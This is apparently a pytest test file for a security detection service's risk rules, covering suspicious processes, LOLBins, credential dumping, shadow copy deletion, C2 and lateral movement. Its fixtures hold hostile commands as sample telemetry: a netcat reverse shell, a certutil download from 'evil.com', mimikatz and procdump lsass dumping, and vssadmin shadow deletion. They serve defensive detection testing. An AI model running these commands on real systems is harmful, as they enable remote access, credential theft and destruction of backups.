import pytest
from unittest.mock import AsyncMock, MagicMock
from app.services.detection.risk_rules import create_default_registry
from app.services.detection.risk_rules.cpu_spike_rule import CpuSpikeRule
from app.services.detection.risk_rules.suspicious_process_rule import SuspiciousProcessRule
from app.services.detection.risk_rules.network_connection_rule import NetworkConnectionRule
from app.services.detection.risk_rules.file_changes_rule import FileChangesRule
from app.services.detection.risk_rules.process_chain_rule import ProcessChainRule
from app.services.detection.risk_rules.injection_rule import InjectionRule
from app.services.detection.risk_rules.living_off_land_rule import LivingOffLandRule
from app.services.detection.risk_rules.registry_rule import RegistryRule
from app.services.detection.risk_rules.credential_dumping_rule import CredentialDumpingRule
from app.services.detection.risk_rules.shadow_copy_rule import ShadowCopyRule
from app.services.detection.risk_rules.c2_communication_rule import C2CommunicationRule
from app.services.detection.risk_rules.lateral_movement_rule import LateralMovementRule
from app.services.detection.risk_rules.mass_file_modification_rule import MassFileModificationRule

pytestmark = pytest.mark.asyncio


async def test_registry_operations():
    registry = create_default_registry()
    # 21 luật: 20 bật mặc định + ddos_syn_flood_ml (công tắc SYN flood, tắt mặc định).
    assert len(registry.get_all_rules()) == 21
    assert len(registry.get_enabled_rules()) == 20

    rule = registry.get_rule("cpu_spike")
    assert rule is not None
    assert rule.name == "CPU Spike Anomaly"

    # Disable a rule
    registry.update_rule_config("cpu_spike", enabled=False, weight=2.0)
    assert len(registry.get_enabled_rules()) == 19
    assert rule.enabled is False
    assert rule.weight == 2.0

    # Unregister a rule
    assert registry.unregister("cpu_spike") is True
    assert registry.get_rule("cpu_spike") is None


async def test_cpu_spike_rule():
    rule = CpuSpikeRule()
    # Low CPU
    score, reason = await rule.evaluate({"cpu_usage": 10.0}, {})
    assert score == 0.0

    # Medium CPU
    score, reason = await rule.evaluate({"cpu_usage": 75.0}, {})
    assert score == 15.0
    assert "Elevated CPU" in reason

    # High CPU
    score, reason = await rule.evaluate({"cpu_usage": 92.0}, {})
    assert score == 30.0
    assert "Critical CPU" in reason


async def test_suspicious_process_rule():
    rule = SuspiciousProcessRule()
    mock_intel = MagicMock()
    mock_intel.check_hash = AsyncMock(return_value={"is_malicious": True})
    context = {"threat_intel_service": mock_intel}

    telemetry = {
        "process_list": [
            {"name": "mimikatz.exe", "is_suspicious": True, "hash": "badhash123"}
        ]
    }

    score, reason = await rule.evaluate(telemetry, context)
    assert score >= 65.0  # 25 (suspicious) + 40 (threat intel)
    assert "mimikatz.exe" in reason
    assert "malicious file hashes" in reason


async def test_suspicious_process_rule_normal_processes_no_fp():
    rule = SuspiciousProcessRule()
    context = {}
    telemetry = {
        "process_list": [
            {"name": "python3", "cmdline": "python3 -m app.main", "exe": "/usr/bin/python3", "is_suspicious": False},
            {"name": "sh", "cmdline": "sh -c sleep 10", "exe": "/bin/sh", "is_suspicious": False},
            {"name": "sleep", "cmdline": "sleep 10", "exe": "/bin/sleep", "is_suspicious": False},
            {"name": "bash", "cmdline": "bash script.sh", "exe": "/bin/bash", "is_suspicious": False},
            {"name": "curl", "cmdline": "curl -s http://localhost", "exe": "/usr/bin/curl", "is_suspicious": False},
            {"name": "sync_worker", "cmdline": "python3 sync_tasks.py", "exe": "/usr/bin/python3", "is_suspicious": False},
        ]
    }
    score, reason = await rule.evaluate(telemetry, context)
    assert score == 0.0
    assert reason == ""


async def test_suspicious_process_rule_temp_directory():
    rule = SuspiciousProcessRule()
    context = {}
    # Running from /tmp
    telemetry = {
        "process_list": [
            {"name": "my_payload", "exe": "/tmp/my_payload", "cmdline": "/tmp/my_payload"}
        ]
    }
    score, reason = await rule.evaluate(telemetry, context)
    assert score == 25.0
    assert "my_payload" in reason

    # Running from /dev/shm
    telemetry2 = {
        "process_list": [
            {"name": "miner", "exe": "/dev/shm/miner", "cmdline": "/dev/shm/miner"}
        ]
    }
    score2, reason2 = await rule.evaluate(telemetry2, context)
    assert score2 == 25.0
    assert "miner" in reason2


async def test_suspicious_process_rule_outbound_network_no_fp():
    rule = SuspiciousProcessRule()
    context = {}
    # Legitimate processes like Code.exe and explorer.exe with outbound network connections must NOT trigger FP
    telemetry = {
        "process_list": [
            {"pid": 1111, "name": "Code.exe", "cmdline": "Code.exe --ms-enable-electron-run-as-node", "exe": "C:\\Program Files\\VS Code\\Code.exe"},
            {"pid": 2222, "name": "explorer.exe", "cmdline": "C:\\Windows\\Explorer.EXE", "exe": "C:\\Windows\\explorer.exe"},
            {"pid": 3333, "name": "sync.exe", "cmdline": "C:\\Windows\\System32\\sync.exe", "exe": "C:\\Windows\\System32\\sync.exe"},
        ],
        "network_connections": [
            {"pid": 1111, "dst_ip": "20.189.173.1", "dst_port": 443, "status": "ESTABLISHED"},
            {"pid": 2222, "dst_ip": "192.168.30.1", "dst_port": 445, "status": "ESTABLISHED"}
        ]
    }
    score, reason = await rule.evaluate(telemetry, context)
    assert score == 0.0
    assert reason == ""


async def test_suspicious_process_rule_nc_reverse_shell():
    rule = SuspiciousProcessRule()
    context = {}
    # nc.exe -e cmd reverse shell should trigger high severity score >= 50
    telemetry = {
        "process_list": [
            {"name": "nc.exe", "cmdline": "nc.exe -e cmd.exe 192.168.30.104 4444", "exe": "C:\\Users\\Public\\nc.exe"}
        ]
    }
    score, reason = await rule.evaluate(telemetry, context)
    assert score >= 50.0
    assert "nc.exe" in reason


async def test_suspicious_process_rule_blacklist_nc_word_boundary():
    rule = SuspiciousProcessRule()
    context = {}
    # 'nc' in cmdline should trigger
    telemetry = {
        "process_list": [
            {"name": "nc", "cmdline": "nc -lvnp 4444", "exe": "/usr/bin/nc"}
        ]
    }
    score, reason = await rule.evaluate(telemetry, context)
    assert score >= 25.0
    assert "nc" in reason

    # 'sync' or 'async' should NOT trigger 'nc'
    telemetry2 = {
        "process_list": [
            {"name": "async_task", "cmdline": "python3 run_async.py", "exe": "/usr/bin/python3"}
        ]
    }
    score2, reason2 = await rule.evaluate(telemetry2, context)
    assert score2 == 0.0
    assert reason2 == ""


async def test_network_connection_rule():
    rule = NetworkConnectionRule()
    mock_intel = MagicMock()
    mock_intel.check_ip = AsyncMock(return_value={"is_malicious": True})
    context = {"threat_intel_service": mock_intel}

    telemetry = {
        "network_connections": [
            {"dst_port": 4444, "dst_ip": "1.2.3.4"}
        ]
    }

    score, reason = await rule.evaluate(telemetry, context)
    assert score == 36.0  # 6 (port) + 30 (threat intelligence)
    assert "uncommon remote endpoint" in reason
    assert "Threat intelligence matched" in reason


async def test_file_changes_rule():
    rule = FileChangesRule()
    score, reason = await rule.evaluate({"file_changes_count": 150}, {})
    assert score == 25.0
    assert "Massive file modifications" in reason


async def test_process_chain_rule():
    rule = ProcessChainRule()
    telemetry = {
        "process_tree": [
            {"parent_name": "EXCEL.EXE", "child_name": "cmd.exe"}
        ],
        "process_list": [
            {"name": "powershell.exe", "parent_name": "WINWORD.EXE"}
        ]
    }

    score, reason = await rule.evaluate(telemetry, {})
    assert score > 0.0
    assert "Process chain anomaly detected" in reason
    assert "EXCEL.EXE" in reason or "WINWORD.EXE" in reason


async def test_injection_rule():
    rule = InjectionRule()
    telemetry = {
        "process_list": [
            {"name": "svchost.exe", "pid": 1234, "is_injected": True}
        ]
    }

    score, reason = await rule.evaluate(telemetry, {})
    assert score == 40.0
    assert "Process injection detected" in reason
    assert "svchost.exe" in reason


async def test_living_off_land_rule():
    rule = LivingOffLandRule()
    telemetry = {
        "process_list": [
            {"name": "powershell.exe", "cmdline": "powershell.exe -enc AAAA-EncodedCommand"}
        ],
        "suspicious_commands": ["certutil -urlcache -f http://evil.com/malware.exe"]
    }

    score, reason = await rule.evaluate(telemetry, {})
    assert score > 0.0
    assert "LOLBin execution detected" in reason


async def test_registry_rule():
    rule = RegistryRule()
    telemetry = {
        "registry_changes": [
            {"key_path": "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", "value_name": "Backdoor"}
        ]
    }

    score, reason = await rule.evaluate(telemetry, {})
    assert score == 25.0
    assert "Suspicious registry modification detected" in reason


async def test_credential_dumping_rule():
    rule = CredentialDumpingRule()
    telemetry = {
        "credential_access_events": [
            {"target_object": "lsass.exe"}
        ],
        "suspicious_commands": ["sekurlsa::logonpasswords"]
    }

    score, reason = await rule.evaluate(telemetry, {})
    assert score > 0.0
    assert "Credential dumping activity detected" in reason


async def test_credential_dumping_rule_normal_lsass_no_fp():
    rule = CredentialDumpingRule()
    # Normal Windows lsass process with empty cmdline or system path
    telemetry = {
        "process_list": [
            {"name": "lsass.exe", "cmdline": ""},
            {"name": "lsass.exe", "cmdline": "C:\\Windows\\system32\\lsass.exe"},
            {"name": "svchost.exe", "cmdline": "C:\\Windows\\system32\\svchost.exe -k DcomLaunch"},
        ]
    }
    score, reason = await rule.evaluate(telemetry, {})
    assert score == 0.0
    assert reason == ""


async def test_credential_dumping_rule_procdump():
    rule = CredentialDumpingRule()
    telemetry = {
        "process_list": [
            {"name": "procdump.exe", "cmdline": "procdump.exe -ma lsass.exe lsass.dmp"}
        ]
    }
    score, reason = await rule.evaluate(telemetry, {})
    assert score >= 80.0
    assert "Credential dumping activity detected" in reason


async def test_shadow_copy_rule():
    rule = ShadowCopyRule()
    telemetry = {
        "shadow_copy_deletion": True,
        "suspicious_commands": ["vssadmin delete shadows /all /quiet"]
    }

    score, reason = await rule.evaluate(telemetry, {})
    assert score == 50.0
    assert "Volume Shadow Copy deletion detected" in reason


async def test_c2_communication_rule():
    rule = C2CommunicationRule()
    telemetry = {
        "dns_queries": [{"query": "malicious.duckdns.org"}],
        "network_connections": [{"dst_port": 8443, "dst_ip": "198.51.100.1"}]
    }

    score, reason = await rule.evaluate(telemetry, {})
    assert score > 0.0
    assert "Possible C2 communication indicator detected" in reason


async def test_lateral_movement_rule():
    rule = LateralMovementRule()
    telemetry = {
        "lateral_movement_events": [
            {"event_type": "smb_session", "target_ip": "192.168.1.50"}
        ],
        "network_connections": [
            {"dst_ip": "192.168.1.10", "dst_port": 445},
            {"dst_ip": "192.168.1.20", "dst_port": 135},
            {"dst_ip": "192.168.1.30", "dst_port": 3389}
        ]
    }

    score, reason = await rule.evaluate(telemetry, {})
    assert score > 0.0
    assert "Lateral movement activity detected" in reason


async def test_mass_file_modification_rule():
    rule = MassFileModificationRule()
    telemetry = {
        "mass_file_modification": True,
        "file_changes_count": 250
    }

    score, reason = await rule.evaluate(telemetry, {})
    assert score == 40.0
    assert "Mass file modification" in reason
